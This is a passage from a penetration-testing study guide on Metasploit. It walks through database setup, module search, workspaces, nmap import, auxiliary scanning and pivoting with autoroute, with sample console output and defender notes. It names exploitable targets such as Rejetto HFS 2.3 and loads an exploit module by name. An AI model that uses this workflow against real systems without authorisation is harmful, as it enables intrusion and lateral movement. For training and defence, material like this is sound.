192.113.124.3. That is the enumeration phase. You fingerprint the FTP
service and find a version with a known flaw. That is vulnerability
scanning. You run the matching exploit with a payload. That is
exploitation. You land a Meterpreter session and run `sysinfo`. That is
post exploitation. Four phases, four different module types, one flow.

**Lab question angle:** "Which module type covers post exploitation?"
Answer: post exploitation modules and Meterpreter. "Which phase uses
Nessus?" Answer: vulnerability scanning.

**Why it works and how defenders stop it:** the phases are also a
detection timeline. Scanning looks like many connections to many ports.
Exploitation looks like one crafted request. Post exploitation looks like
unusual local commands. Defenders place a control at each phase, which is
why segmentation and logging matter as much as patching.

**Memory aid:** Auxiliary reads, exploit enters, Meterpreter stays, post
modules take.

### 3.9 The MSF Database and Installation

**In one line:** the MSF database is a PostgreSQL store that remembers
every host, port, credential, and loot item, and it must be running before
the console is useful.

**Theory in simple words.** The Metasploit Framework Database, `msfdb`, is
an integral part of the framework. It keeps track of all your assessments
and host data scans. MSF uses PostgreSQL as its primary database server, so
the PostgreSQL service must be running and configured correctly. The
database also imports and stores scan results from third-party tools such
as Nmap and Nessus.

Analogy: a case file. Without it you have a pile of printouts on the desk.
With it, every statement is filed under a host name and you can answer
"what did we find on this machine" in one command.

**How it works.** The course gives four installation steps:

1. Update your repositories and upgrade the framework to the latest
   version.
2. Start and enable the PostgreSQL database service.
3. Initialise the Metasploit Framework Database with `msfdb`.
4. Launch msfconsole.

Step 2 has two verbs for a reason. `start` runs the service now. `enable`
makes it start at boot. You want both, because a reboot in the middle of an
engagement should not cost you your database.

**Hands-on: enable and start PostgreSQL.**

`systemctl` is the service manager on Kali. `enable` sets boot behaviour,
`start` runs it now, and `status` reports the result.

```bash
sudo systemctl enable postgresql
```

Sample output:

```text
Synchronizing state of postgresql.service with SysV service script
with /lib/systemd/systemd-sysv-install.
Executing: /lib/systemd/systemd-sysv-install enable postgresql
```

Then start it and check:

```bash
sudo systemctl start postgresql
sudo systemctl status postgresql
```

Sample output:

```text
* postgresql.service - PostgreSQL RDBMS
     Loaded: loaded (/lib/systemd/system/postgresql.service;
             enabled; vendor preset: disabled)
     Active: active (exited) since Tue 2021-11-09 19:28:39 EST; 15min ago
   Main PID: 721 (code=exited, status=0/SUCCESS)
      Tasks: 0 (limit: 4656)
     Memory: 0B
        CGroup: /system.slice/postgresql.service
```

How to read it:

- `Loaded: ... enabled` confirms the enable step worked. It will start at
  boot.
- `Active: active (exited)` looks alarming and is normal. The unit starts
  the PostgreSQL cluster and then exits, so the unit itself has no running
  process. The database is still running under its own service.
- `Main PID: 721 (code=exited, status=0/SUCCESS)` confirms a clean exit.
  `status=0` is success.
- `Tasks: 0` and `Memory: 0B` follow from the exit. They are not an error.

The leading bullet in the real output is a coloured service-state glyph.
It is shown here as `*` to keep the guide ASCII.

**Useful variations:**

- `sudo systemctl restart postgresql` after a configuration change.
- `sudo systemctl is-enabled postgresql` prints just `enabled` or
  `disabled`, which is easier to script.
- `ss -lntp | grep 5432` confirms something is listening on the PostgreSQL
  port.

**Common mistakes and fixes:**

- Reading `active (exited)` as a failure. Fix: check `status=0/SUCCESS` and
  the listening port. The unit is designed to exit.
- Starting the service but never enabling it. Fix: run `enable` too, or the
  database is gone after the next reboot.
- Running msfconsole before the database is up. Fix: start PostgreSQL
  first, then the console. `db_status` will tell you if you got the order
  wrong.

**Worked example.** You boot a fresh Kali VM. You run `systemctl enable
postgresql`, then `start`, then `status`, and see `active (exited)` with
`status=0/SUCCESS`. You open msfconsole and run `db_status`. It answers
`Connected to msf. Connection type: postgresql.` The setup is done and
every database command in the rest of this module will now work.

**Lab question angle:** "Which database does MSF use?" Answer: PostgreSQL.
"What does `systemctl enable` do that `start` does not?" Answer: `enable`
sets the service to start at boot, `start` only runs it now.

**Why it works and how defenders stop it:** the database is local to the
attacker machine, so defenders never see it. What they see is the traffic
that fills it. The practical risk for you is different: a database that is
not running silently breaks half your commands, which is why `db_status` is
the first check after any restart.

**Memory aid:** Enable, start, status, then console.

### 3.10 msfdb and the db_ Commands

**In one line:** `msfdb` manages the database service from the shell, and
the `db_` commands manage it from inside the console.

**Theory in simple words.** There are two layers of database control and
the course shows both.

Outside the console, `msfdb` is the management script. Its subcommands are
`init`, `reinit`, `delete`, `start`, `stop`, `status`, and `run`. It also
accepts a `PGPORT` environment variable if your PostgreSQL listens on a
non-default port.

Inside the console, the `db_` family connects, imports, exports, and
reports. The course lists nine: `db_connect`, `db_disconnect`, `db_export`,
`db_import`, `db_nmap`, `db_rebuild_cache`, `db_remove`, `db_save`, and
`db_status`.

Analogy: `msfdb` is the building's power switch. The `db_` commands are the
switches inside each room. You need the building power on before any room
switch does anything.

**How it works:**

1. `msfdb init` creates the database, the user, and the schema.
2. `msfdb start` starts the service without touching the data.
3. `msfdb status` reports whether the service is up.
4. Inside the console, `db_status` reports whether this console is
   connected to it.
5. `db_import` reads a file. `db_nmap` runs a scan and imports the result.
6. `db_export` writes the whole workspace out for a report.

**Hands-on: read the msfdb help, then check the connection.**

`sudo msfdb` with no subcommand prints the usage block.

```bash
sudo msfdb
```

Sample output:

```text
Manage the metasploit framework database

  You can use an specific port number for the PostgreSQL connection
  setting the PGPORT variable in the current shell.

  Example: PGPORT=5433 msfdb init

  msfdb init     start and initialize the database
  msfdb reinit   delete and reinitialize the database
  msfdb delete   delete database and stop using it
  msfdb start    start the database
  msfdb stop     stop the database
  msfdb status   check service status
  msfdb run      start the database and run msfconsole
```

Then, inside the console:

```text
msf6 > db_status
```

Sample output:

```text
Connected to msf. Connection type: postgresql.
```

How to read it:

- `init` is the one you run once. It creates and starts.
- `reinit` deletes and recreates. Use it when the schema is broken, not to
  fix a connection problem.
- `delete` removes the database and stops using it. This is destructive.
- `run` is the shortcut that starts the database and opens the console in
  one step.
- `Connected to msf. Connection type: postgresql.` is the only line that
  matters. If you see it, `hosts`, `services`, `creds`, and `loot` will
  work.

**Useful variations:**

- `db_connect` with a full connection string to point at a remote
  PostgreSQL.
- `db_disconnect` to detach without stopping the service.
- `db_export -f xml /root/report.xml` to write the workspace out.
- `db_rebuild_cache` after a large import, if searches feel slow.

**Common mistakes and fixes:**

- Running `msfdb init` as a normal user. Fix: use `sudo`, because it creates
  a database role and writes under `/usr/share`.
- Running `msfdb reinit` to fix a connection error. Fix: check `msfdb
  status` and `db_status` first. Reinit destroys data.
- Expecting `db_status` to fail when PostgreSQL is down. Fix: it reports
  the failure, but the console still opens. Always read the line rather
  than assuming.

**Worked example.** You open the console and `hosts` prints an empty table.
You run `db_status` and see `Connection type: postgresql.` so the database
is fine and the workspace is simply empty. You run `workspace -a Lab` and
`hosts` again. Still empty, because a new workspace starts clean. The
lesson: an empty table can mean no connection or no data, and `db_status`
tells you which.

**Lab question angle:** "Which command checks the database connection from
inside the console?" Answer: `db_status`. "Which msfdb subcommand deletes
the database?" Answer: `msfdb delete`.

**Why it works and how defenders stop it:** none of this touches the
target, so there is nothing to detect. The defender-relevant part is what
the database holds: a complete record of what you found. That is also why
`db_export` matters at reporting time.

**Memory aid:** msfdb outside, db_ inside, db_status to be sure.

### 3.11 The search Command and Its Filters

**In one line:** `search` finds modules by keyword or by filter, and the
filters are what turn a list of thousands into a list of five.

**Theory in simple words.** MSF ships with thousands of modules. Typing
`show exploits` and reading the whole list is not a plan. `search` takes a
keyword or a set of filters and returns only the matches.

The course prints four example searches on page 8:

```text
search cve:2009 type:exploit
search cve:2009 type:exploit platform:-Linux
search cve:2009 -s name
search type:exploit -s type -r
```

And one real search on the same page:

```text
msf6 > search cve:2017 type:exploit platform:-windows
```

Analogy: a library catalogue. You can ask for everything (useless), or you
can ask for "exploit modules, published in 2017, that are not for Windows"
(useful). The filters are the difference.

**How it works:**

1. `search` with a bare word matches the module name and description.
2. `cve:YYYY` matches modules that reference that CVE year.
3. `type:exploit` restricts to one module type. `type:auxiliary` is the
   other common one.
4. `platform:-Linux` means "not Linux". The minus sign negates a filter.
5. `-s name` sorts by the name column. `-s type` sorts by type.
6. `-r` reverses the sort order.

**Hands-on: search by CVE and platform.**

The command below asks for exploit modules from 2017 that are not for
Windows.

```text
msf6 > search cve:2017 type:exploit platform:-windows
```

How to read the result. The notes do not capture this particular table, so
it is not reproduced. The first captured search table in this module is on
page 15 and is shown in block 3.22. It has five columns, and they always
mean the same thing:

- `#` is the row number, used with `use <number>`.
- `Name` is the module path. This is what you type after `use`.
- `Disclosure Date` is when the vulnerability became public.
- `Rank` is the reliability rating.
- `Description` is the human-readable name.

**Useful variations:**

- `search ms17_010` finds every module that mentions the exploit by name.
- `search type:auxiliary smb` narrows to SMB auxiliary modules.
- `search cve:2017-0144` with the full CVE number is more precise than the
  year alone.
- `search platform:windows type:exploit rank:excellent` keeps only the
  most reliable modules.
- `search -h` prints every filter the installed version supports.

**Common mistakes and fixes:**

- Searching for a product name and getting hundreds of rows. Fix: add
  `type:` and `platform:`.
- Forgetting the minus sign means "not". Fix: `platform:-windows` excludes
  Windows. `platform:windows` includes it.
- Assuming a search hit means the target is vulnerable. Fix: a module
  existing is not a vulnerability. You still have to check the version.

**Worked example.** You find SMB open on a Windows host and you suspect
MS17-010. You run `search ms17_010` and get three exploit modules and one
auxiliary scanner. You read the ranks, pick the scanner first to confirm,
then pick the exploit. The search turned a guess into a shortlist.

**Lab question angle:** "What does `platform:-windows` mean in a search?"
Answer: match modules that are not for the Windows platform. "Which flag
sorts search results?" Answer: `-s`, and `-r` reverses the order.

**Why it works and how defenders stop it:** search is local and invisible.
The defender-relevant point is that the module list is public, so an
attacker's shortlist is predictable from your version numbers. Hiding
versions and patching known CVEs removes the modules from the shortlist.

**Memory aid:** Keyword finds, filter narrows, minus excludes, `-s` sorts.

### 3.12 The connect Command

**In one line:** `connect` is netcat built into msfconsole, and its one
advantage over netcat is that it follows the routes you added for pivoting.

**Theory in simple words.** The help text on page 9 describes it exactly:
communicate with a host, similar to interacting via netcat, taking
advantage of any configured session pivoting.

That last clause is the reason it exists. When you have a route through a
compromised host, plain netcat on your machine cannot reach the far subnet.
`connect` runs inside MSF, so it uses MSF's routing table.

Analogy: netcat is a phone that only dials numbers on your own exchange.
`connect` is the same phone with an internal transfer feature, so it can
reach extensions on the branch office network.

**How it works:**

1. You type `connect <host> <port>`.
2. MSF checks its routing table for a route to that host.
3. If a route exists, the connection goes through the session that
   provides it.
4. If no route exists, the connection goes out directly from your machine.
5. You get an interactive channel. Type a request, read the response.

**Hands-on: read the help, then grab a banner.**

`connect -h` prints the option list. Reading it once saves you guessing.

```text
msf6 > connect -h
```

Sample output:

```text
Usage: connect [options] <host> <port>

Communicate with a host, similar to interacting via netcat, taking
advantage of any configured session pivoting.

OPTIONS:

    -C        Try to use CRLF for EOL sequence.
    -P <opt>  Specify source port.
    -S <opt>  Specify source address.
    -c <opt>  Specify which Comm to use.
    -h        Help banner.
    -i <opt>  Send the contents of a file.
    -p <opt>  List of proxies to use.
    -s        Connect with SSL.
    -u        Switch to a UDP socket.
    -w <opt>  Specify connect timeout.
    -z        Just try to connect, then return.
```

Then connect to a web server:

```text
msf6 > connect 192.168.2.1 80
```

How to read it:

- `-C` adds a carriage return and line feed. Some old services need CRLF
  before they answer.
- `-P` and `-S` set the source port and source address. Useful when a
  filter allows only one source.
- `-i` sends a file, which is how you push a raw HTTP request from disk.
- `-p` chains through a proxy list.
- `-s` wraps the connection in TLS. Use it for 443 and 8443.
- `-u` switches to UDP. Use it for SNMP and DNS.
- `-w` sets a timeout so a filtered port does not hang your console.
- `-z` connects and immediately returns. That is a port check, not a
  session.

The response to `connect 192.168.2.1 80` is an HTTP banner. The notes state
that the banner text is not legible in the capture, with only the fragment
`Via: 10.10.10.5:467479` readable. That fragment is a proxy header, which
tells you the target sits behind a proxy.

**Useful variations:**

- Send a raw request: `connect 10.4.22.173 80` then type
  `GET / HTTP/1.0` and press Enter twice.
- TLS: `connect -s 10.4.22.173 443`.
- UDP: `connect -u 10.4.25.28 161`.
- Port check only: `connect -z 10.4.22.173 445`.

**Common mistakes and fixes:**

- Typing an HTTP request without a blank line at the end. Fix: press Enter
  twice. HTTP needs the empty line to know the headers are finished.
- Using `connect` for a port scan. Fix: use `connect -z` in a loop, or use
  an auxiliary scanner. `connect` is for one host at a time.
- Expecting `connect` to work through a route you have not added. Fix: run
  `autoroute` first, then `connect`.

**Worked example.** You have a Meterpreter session on 192.86.140.3 and a
route to 192.113.124.0/24. You run `connect 192.113.124.3 80` and type a
`GET / HTTP/1.0` request. The response comes back through the session. That
is the pivot working at the console level, before you even start a SOCKS
proxy.

**Lab question angle:** "What does `connect` do that netcat cannot?"
Answer: it uses MSF's configured session pivoting, so it can reach hosts
behind a compromised machine. "Which flag makes `connect` use UDP?"
Answer: `-u`.

**Why it works and how defenders stop it:** the traffic still originates
from the compromised host, so a firewall sees an internal connection and
allows it. That is exactly why segmentation matters. A host that can reach
everything makes a perfect pivot.

**Memory aid:** `connect` is netcat that knows the way through.

### 3.13 Workspaces

**In one line:** a workspace is a separate database namespace, so two
engagements never mix their hosts, services, and loot.

**Theory in simple words.** Workspaces keep track of all your hosts, scans,
and activities. The course says they are extremely useful during
penetration tests because they let you sort and organise your data by
target or organisation. MSFconsole can create, manage, and switch between
multiple workspaces.

Analogy: separate case folders on a desk. Same desk, same filing cabinet,
but the "Bank" folder never contains a page from the "Hospital" folder.

**How it works:**

1. Every console starts in the `default` workspace.
2. `workspace -a Name` creates a workspace and switches to it.
3. `workspace` with no argument lists all workspaces and marks the current
   one with `*`.
4. `workspace Name` switches to an existing workspace.
5. Every `hosts`, `services`, `creds`, and `loot` command reads only the
   current workspace.
6. `workspace -d Name` deletes a workspace and everything in it.

**Hands-on: create a workspace and prove the data is separate.**

The capture on page 10 shows the full cycle: create, list, look, switch
back, look again.

```text
msf6 > workspace -a Test
```

Sample output:

```text
[*] Added workspace: Test
[*] Workspace: Test
msf6 > workspace

default
* Test

msf6 > hosts

Hosts

address  mac  name  os_name  os_flavor  os_sp  purpose  info  comments


msf6 > workspace default
[*] Workspace: default

msf6 > hosts

Hosts

address  mac  name  os_name  os_flavor  os_sp  purpose  info  comments

192.168.2.1  Unknown device
```

How to read it:

- `Added workspace: Test` confirms creation. `Workspace: Test` confirms the
  switch, which happens automatically with `-a`.
- The `*` in the list marks the current workspace. `default` has no star
  because you are in `Test`.
- `hosts` in `Test` prints the header row and nothing else. The workspace
  is new, so it is empty.
- After `workspace default`, `hosts` shows `192.168.2.1` with the note
  `Unknown device`. That row was in `default` all along. It was invisible
  from `Test`.

That last point is the whole lesson. The data did not disappear. You were
looking in a different folder.

**Useful variations:**

- `workspace -a Win2k12` creates a second workspace. The capture on page 10
  shows exactly this.
- `workspace -v` lists workspaces with their host counts.
- `workspace -d Test` deletes. It asks for confirmation.
- `workspace -r old new` renames.

**Common mistakes and fixes:**

- Wondering why `hosts` is empty after an import. Fix: run `workspace` and
  check the star. You probably imported into a different workspace.
- Creating a workspace per host. Fix: one workspace per engagement or per
  target organisation, not per machine.
- Deleting a workspace to "clean up". Fix: `db_export` first. Deletion
  takes the loot with it.

**Worked example.** You start a lab with three targets. You create
`workspace -a Lab4`. You scan and import. `hosts` shows three rows. The
next day you start a different lab and create `workspace -a Lab5`. `hosts`
is empty, and the three rows from yesterday are still in `Lab4`. You can
switch back at any time and everything is where you left it.

**Lab question angle:** "How do you create and switch to a new workspace in
one command?" Answer: `workspace -a Name`. "Which workspace does a new
console start in?" Answer: `default`.

**Why it works and how defenders stop it:** workspaces are local
bookkeeping. The defender never sees them. For you they prevent the most
common reporting error in a lab exam: attributing a finding to the wrong
host because two engagements shared one table.

**Memory aid:** One engagement, one workspace, one star.

### 3.14 Importing Nmap XML with db_import

**In one line:** `db_import` reads a scan file that another tool produced
and fills the database with its hosts and services.

**Theory in simple words.** The database can import and store scan results
from third-party tools such as Nmap and Nessus. The workflow is two steps:
run the scan outside MSF and write XML, then import the XML inside MSF.

The reason to do it this way is speed and habit. You already know nmap. You
may already have scan files from earlier in the engagement. Importing them
means you do not rescan.

Analogy: photographing a paper document and filing the photo. The scan
already happened on paper. The import puts it in the cabinet where you can
search it.

**How it works:**

1. Run nmap with `-oX` and a filename. XML is the format MSF reads.
2. Open msfconsole and select the workspace you want.
3. Run `db_import <path>`.
4. MSF parses the file and writes one host row and one row per open port.
5. `hosts` and `services` now show the results.

**Hands-on: scan to XML, then import.**

`-oX` writes XML output. The filename here has no extension, which is fine
because MSF reads the content, not the name.

```bash
nmap -Pn -sV -O 10.4.22.173 -oX windows_server_2012
```

Part by part:

- `nmap` is the scanner.
- `-Pn` skips host discovery and treats the host as up. Needed when ICMP is
  blocked.
- `-sV` probes each open port for a service version.
- `-O` tries to identify the operating system.
- `10.4.22.173` is the target.
- `-oX windows_server_2012` writes XML to that file in the current
  directory.

Then import it:

```text
msf5 > workspace -a Win2k12
[*] Added workspace: Win2k12
[*] Workspace: Win2k12
msf5 > db_import /root/windows_server_2012
```

Sample output:

```text
[*] Importing 'Nmap XML' data
[*] Import: Parsing with 'Nokogiri v1.10.7'
[*] Importing host 10.4.22.173
[*] Successfully imported /root/windows_server_2012
```

How to read it:

- `Importing 'Nmap XML' data` confirms MSF recognised the file type. If the
  file were malformed you would get an error here instead.
- `Parsing with 'Nokogiri v1.10.7'` names the XML library. It is noise, but
  it tells you the parse actually ran.
- `Importing host 10.4.22.173` is the useful line. One line per host.
- `Successfully imported` is the completion marker. Without it, the import
  did not finish.

**Useful variations:**

- `db_import /root/scan.nessus` for a Nessus file. MSF detects the format.
- `db_import /root/` on a directory imports every supported file inside.
- `db_import` with no argument prints the usage and the supported formats.
- `services -R` after an import re-runs the version detection on the stored
  hosts.

**Common mistakes and fixes:**

- Importing plain text nmap output. Fix: use `-oX`. `-oN` is for humans and
  cannot be imported.
- Importing into the wrong workspace. Fix: run `workspace` first and check
  the star.
- Importing the same file twice. Fix: MSF merges rather than duplicates,
  but the timestamps update. Import once and note the time.

**Worked example.** You have an old engagement folder with
`windows_server_2012` in it. You create a workspace, import the file, and
run `services`. Seven ports appear with versions, including
`HttpFileServer httpd 2.3` on port 80. You did not touch the target. You
recovered a whole scan from a file.

**Lab question angle:** "Which nmap flag produces a file that `db_import`
can read?" Answer: `-oX`, XML output. "What does `db_import` do?" Answer:
it parses a scan file from a third-party tool and stores the hosts and
services in the current workspace.

**Why it works and how defenders stop it:** the import is local. The
defender-relevant part is the scan that produced the file, which is exactly
as detectable as any other nmap run. Importing does not hide the original
traffic.

**Memory aid:** Scan with `-oX`, import with `db_import`, read with
`services`.

### 3.15 hosts and services

**In one line:** `hosts` lists the machines in the workspace and `services`
lists the ports on them, and together they are your engagement inventory.

**Theory in simple words.** These two commands read the database. They do
not scan anything. Whatever is in the table came from `db_nmap`,
`db_import`, or a module that wrote its results back.

The capture on page 11 shows both tables after the import in block 3.14.

Analogy: `hosts` is the list of buildings on your route. `services` is the
list of doors and windows on each building.

**How it works:**

1. `hosts` prints one row per machine: address, MAC, name, OS, flavour,
   service pack, purpose, info, comments.
2. `services` prints one row per open port: host, port, protocol, service
   name, state, and extra info.
3. Both read only the current workspace.
4. Both accept filters. `hosts -h` and `services -h` list them.
5. Modules can write back. A successful `smb_version` run adds or updates a
   service row.

**Hands-on: read the two tables.**

```text
msf5 > hosts
```

Sample output:

```text
Hosts

address     os_name       purpose
10.4.22.173 Windows 2012  server
```

The capture prints nine columns. The six that are empty for this host are
omitted here.

Then:

```text
msf5 > services
```

Sample output:

```text
Services

host        port  name             state  info
10.4.22.173 80    http             open   HttpFileServer httpd 2.3
10.4.22.173 135   msrpc            open   Microsoft Windows RPC
10.4.22.173 139   netbios-ssn      open   Windows netbios-ssn
10.4.22.173 445   microsoft-ds     open   Windows 2008 R2 - 2012
10.4.22.173 3389  ssl/ms-wbt-server open
10.4.22.173 49154 msrpc            open   Microsoft Windows RPC
10.4.22.173 49155 msrpc            open   Microsoft Windows RPC
```

Every row is `tcp`, so the proto column is omitted. The info column is
shortened where it was too wide for the page.

How to read it:

- In `hosts`, `os_name` holds `Windows 2012` and `purpose` holds `server`.
  The columns are easy to misread because the row is sparse.
- In `services`, `info` is the version string from the scan. The most
  valuable cell is `HttpFileServer httpd 2.3` on port 80, because that
  version has a known remote command execution flaw.
- `ssl/ms-wbt-server` on 3389 is RDP. The name looks odd because the probe
  saw a TLS handshake first.
- The two `msrpc` rows on 49154 and 49155 are dynamic RPC ports. They are
  normal on Windows and rarely the way in.

**Useful variations:**

- `hosts -c address,os_name` prints only those columns. Cleaner output.
- `services -p 445` shows only port 445.
- `services -s http` filters by service name.
- `services -u` shows only ports that have no version yet, which is your
  to-do list.
- `hosts -S host` sorts by a column.

**Common mistakes and fixes:**

- Reading `hosts` and concluding there is no OS. Fix: the OS column fills
  only if the scan used `-O` or a module identified it.
- Trusting `state open` without a version. Fix: `info` empty means the
  probe did not identify the service. Run a targeted scan.
- Forgetting that `services` shows only what was scanned. Fix: a missing
  port is not a closed port. It may be unscanned.

**Worked example.** After the import you run `services` and see port 80
with `HttpFileServer httpd 2.3`. You search MSF for `rejetto` and find an
exploit module. The inventory table told you which door to try first,
before you ran a single exploit.

**Lab question angle:** "Which command lists open ports stored in the
database?" Answer: `services`. "Where does the data in `hosts` come from?"
Answer: from `db_nmap`, `db_import`, or modules that write their results
back. It is not live.

**Why it works and how defenders stop it:** the tables are a record of what
you already did. Defenders cannot see them. What they can see is the
pattern of a full port scan followed by version probes, which is why
rate-limiting and scan detection still matter.

**Memory aid:** `hosts` is the buildings, `services` is the doors.

### 3.16 db_nmap

**In one line:** `db_nmap` runs nmap from inside msfconsole and writes the
result straight into the database, so there is no file to import.

**Theory in simple words.** `db_nmap` is a wrapper. It takes the nmap
arguments you already know, runs the scan, parses the XML that nmap
produces internally, and stores the hosts and services in the current
workspace. The console prints the nmap output with a `[*] Nmap:` prefix on
every line.

The prefix is the only visual difference from a normal nmap run. It exists
so you can tell wrapped tool output from MSF's own messages.

Analogy: `db_import` is posting a letter you wrote earlier. `db_nmap` is
dictating the letter and having it filed in one step.

**How it works:**

1. You type `db_nmap` followed by normal nmap flags.
2. MSF runs nmap as a child process with XML output.
3. Each output line is echoed to the console with the `[*] Nmap:` prefix.
4. When the scan ends, MSF parses the XML.
5. Hosts and services appear in the database for the current workspace.
6. `hosts` and `services` show the result immediately.

**Hands-on: scan straight into the database.**

```text
msf5 > db_nmap -Pn -sV -O 10.4.22.173
```

Sample output:

```text
[*] Nmap: Starting Nmap 7.70 ( https://nmap.org ) at 2021-11-11 05:45 IST
[*] Nmap: Nmap scan report for 10.4.22.173
[*] Nmap: Host is up (0.0091s latency).
[*] Nmap: Not shown: 993 filtered ports
[*] Nmap: PORT     STATE SERVICE       VERSION
[*] Nmap: 80/tcp   open  http          HttpFileServer httpd 2.3
[*] Nmap: 135/tcp  open  msrpc         Microsoft Windows RPC
[*] Nmap: 139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp  open  microsoft-ds  Windows 2008 R2 - 2012
[*] Nmap: 3389/tcp open  ssl/ms-wbt-server?
[*] Nmap: 49154/tcp open msrpc        Microsoft Windows RPC
[*] Nmap: 49155/tcp open msrpc        Microsoft Windows RPC
[*] Nmap: Warning: OSScan results may be unreliable because we
[*] Nmap: could not find at least 1 open and 1 closed port
[*] Nmap: Device type: general purpose
[*] Nmap: Running (JUST GUESSING): Microsoft Windows 2012 (98%)
[*] Nmap: OS CPE: cpe:/o:microsoft:windows_server_2012
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 85.46 seconds
```

How to read it:

- `Not shown: 993 filtered ports` means 993 ports were filtered, not
  closed. A firewall is dropping them silently. That is why the scan took
  85 seconds.
- The seven open ports are the ones that matter. Port 80 runs
  `HttpFileServer httpd 2.3`, which is the Rejetto HFS version with a known
  remote command execution flaw.
- `ssl/ms-wbt-server?` has a question mark because the probe was not
  certain. Port 3389 is RDP regardless.
- `Running (JUST GUESSING)` means the OS guess is weak. The scan could not
  find a closed port to compare against, which is common behind a firewall.
- The long OS-guess lines are shortened here. The capture prints several
  guesses on one line each.

**Useful variations:**

- `db_nmap -sS -p- 10.4.22.173` for a full TCP port scan into the database.
- `db_nmap -sU -p161 10.4.25.28` for a UDP scan of SNMP.
- `db_nmap -A 10.4.22.173` for aggressive scan with scripts.
- `db_nmap --script smb-os-discovery 10.4.22.173` to run a single NSE
  script and store the result.

**Common mistakes and fixes:**

- Adding `-oX` to a `db_nmap` command. Fix: `db_nmap` handles the XML
  itself. Adding `-oX` writes a second file you do not need.
- Expecting `db_nmap` to work with the database down. Fix: run `db_status`
  first. Without a connection the scan still runs but nothing is stored.
- Forgetting that the scan lands in the current workspace. Fix: check the
  star with `workspace` before you scan.

**Worked example.** You create a workspace, run `db_nmap -Pn -sV -O
10.4.22.173`, and wait 85 seconds. Then you run `services` and see the same
seven ports in a clean table. You never touched a file. That is the
difference from block 3.14, where the scan and the import were two steps.

**Lab question angle:** "What is the difference between `db_nmap` and
`db_import`?" Answer: `db_nmap` runs the scan and stores the result in one
step, `db_import` reads a file that was produced earlier. "Why does every
line start with `[*] Nmap:`?" Answer: MSF prefixes wrapped tool output so
you can tell it apart from its own messages.

**Why it works and how defenders stop it:** the traffic is a normal nmap
scan, so it is exactly as detectable as one. The database part is local.
Defenders see the scan, not the storage.

**Memory aid:** `db_nmap` scans and files in one move.

### 3.17 Auxiliary Modules and the Lab Path

**In one line:** auxiliary modules do the reading work, and the lab on page
12 uses them twice: once on the first target and once on the second target
after a pivot.

**Theory in simple words.** The course gives four facts about auxiliary
modules:

- They perform functionality such as scanning, discovery, and fuzzing.
- They can do both TCP and UDP port scanning and enumerate information from
  services such as FTP, SSH, and HTTP.
- They can be used during information gathering and during post
  exploitation.
- They can discover hosts and scan ports on a different subnet after you
  have initial access on a target.

That last point is the one that makes them more than a scanner. An
auxiliary module runs inside MSF, so it can use MSF's routes. That is how
you scan a network you cannot reach directly.

The lab path on the same page is four steps:

1. Use auxiliary modules to discover open ports on the first target.
2. Exploit the service on the target to obtain a foothold.
3. Use the foothold to access other systems on a different subnet
   (pivoting).
4. Use auxiliary modules to scan for open ports on the second target.

The diagram shows a switch with two targets behind it.

Analogy: you cannot see into the next room, but you can pass a torch to
someone standing in the doorway. The auxiliary module is the torch and the
foothold is the person.

**How it works:**

1. You scan the first target and find an exploitable service.
2. You exploit it and get a session.
3. You look at the target's second network interface and note its subnet.
4. You add a route to that subnet through the session.
5. You run an auxiliary scanner against the second subnet. The traffic goes
   through the session.
6. You repeat the process on whatever you find there.

**Hands-on: read a module path and load it.**

The capture on page 12 shows an exploit module already loaded, which is the
end of step 2 in the lab path.

```text
msf5 exploit(unix/webapp/xoda_file_upload) > exploit
```

How to read it:

- The prompt is `exploit(...)`, so an exploit module is loaded.
- The path inside the brackets has four parts separated by slashes:
  `unix` is the platform, `webapp` is the category, and
  `xoda_file_upload` is the module name. The leading `exploit` is the type.
- Typing `exploit` runs it. `run` does the same thing. Both work in an
  exploit module.

To reach that prompt you would type:

```text
msf5 > use exploit/unix/webapp/xoda_file_upload
```

The output is the prompt change itself. The capture does not include the
exploit result, so it is not reproduced here.

**Useful variations:**

- `show auxiliary` lists every auxiliary module.
- `search type:auxiliary smb` narrows to SMB auxiliary modules.
- `use auxiliary/scanner/portscan/tcp` for the TCP port scanner.
- `use auxiliary/scanner/portscan/udp` for the UDP port scanner.

**Common mistakes and fixes:**

- Running an auxiliary scanner against a host you can only reach through a
  session, without adding a route. Fix: run `autoroute` first. See block
  3.18.
- Using `exploit` in an auxiliary module. Fix: use `run`. `exploit` works
  in some versions but `run` is the correct verb for auxiliary.
- Treating an auxiliary module as harmless. Fix: some auxiliary modules
  send malformed traffic and can crash a service. Read the description
  before you run it against production.

**Worked example.** You scan the first target and find a web application
with a file upload flaw. You load `exploit/unix/webapp/xoda_file_upload`
and run it. You get a shell as `www-data`. You run `ifconfig` and see a
second interface on 192.113.124.2. That is the doorway to the next subnet,
and it is exactly the lab path the course describes.

**Lab question angle:** "Can auxiliary modules be used after exploitation?"
Answer: yes. They can discover hosts and scan ports on a different subnet
through a session. "What are the four steps of the lab path?" Answer: scan
the first target, exploit it for a foothold, pivot to the second subnet,
scan the second target.

**Why it works and how defenders stop it:** an auxiliary module is only as
powerful as the route it has. Defenders break the chain by limiting what a
compromised host can reach. Egress filtering and internal segmentation turn
a foothold into a dead end.

**Memory aid:** Auxiliary reads, the foothold is the doorway, the route is
the corridor.

### 3.18 Pivoting with autoroute and the TCP Port Scanner

**In one line:** `autoroute` tells MSF to send traffic for a subnet through
a session, and the TCP port scanner then reaches hosts you cannot route to
yourself.

**Theory in simple words.** A pivot is using one compromised host as a
gateway to another network. MSF does it in two commands: `autoroute` adds
the route, and any module you run afterwards uses it.

The capture on page 13 shows the whole sequence. First `ifconfig` on the
victim, which reveals two interfaces. Then `autoroute`, which adds a route
to the second subnet. Then the port scanner, which finds three open ports
on a host in that subnet.

Analogy: you are in building A and you need building C, but the street
between them is closed to you. Building B has a connecting corridor. You
walk through B. `autoroute` is the sign that says "for C, go through B".

**How it works:**

1. You get a session on the first target.
2. You run `ifconfig` or `ip a` in that session to find its other
   interfaces.
3. You note the subnet on the second interface.
4. You run `autoroute -s <subnet>` in Meterpreter. MSF adds a route through
   the session.
5. You run an auxiliary scanner with `RHOSTS` set to an address in that
   subnet.
6. The scanner's packets go into the session, out of the victim's second
   interface, and reach the second target.

**Hands-on: read the victim's interfaces, add the route, scan.**

First, the interfaces:

```text
www-data@victim-1:/app/files$ ifconfig
```

Sample output:

```text
eth0      Link encap:Ethernet  HWaddr 02:42:c0:56:8c:03
          inet addr:192.86.140.3  Bcast:192.86.140.255  Mask:255.255.255.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
